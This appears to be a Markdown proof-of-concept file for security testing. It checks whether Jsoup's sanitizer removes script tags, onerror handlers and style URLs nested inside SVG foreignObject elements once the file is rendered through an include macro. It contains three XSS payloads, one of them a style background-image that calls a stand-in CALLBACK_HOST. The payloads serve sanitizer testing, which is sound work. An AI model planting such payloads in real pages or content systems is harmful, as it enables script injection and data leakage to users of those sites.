# foreignObject SVG Bypass PoC

Tests whether Jsoup's cleaner recurses into `<foreignObject>` children and strips
disallowed tags/attributes. Include this file via the Include macro (rendered as Markdown).

## Test 1 — script inside foreignObject

<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <foreignObject width="100" height="100">
    <script xmlns="http://www.w3.org/1999/xhtml">document.title='XSS-foreignObject-script'</script>
  </foreignObject>
</svg>

## Test 2 — onerror event handler inside foreignObject

<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1">
  <foreignObject width="1" height="1">
    <img xmlns="http://www.w3.org/1999/xhtml" src="x" onerror="document.title='XSS-foreignObject-img'"/>
  </foreignObject>
</svg>

## Test 3 — inline style inside foreignObject (CSS exfil within SVG context)

<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1">
  <foreignObject width="1" height="1">
    <div xmlns="http://www.w3.org/1999/xhtml"
         style="background-image:url('https://CALLBACK_HOST/foreignobject-style')">x</div>
  </foreignObject>
</svg>

## Expected result
- **Secure**: Jsoup strips `<script>`, `onerror`, and the style URL — none of the above fires.
- **Vulnerable**: page title changes to `XSS-foreignObject-*`, or CALLBACK_HOST receives a request.

Check the browser console and page title after the macro renders. If document.title changed,
the sanitizer did not recurse into foreignObject children.
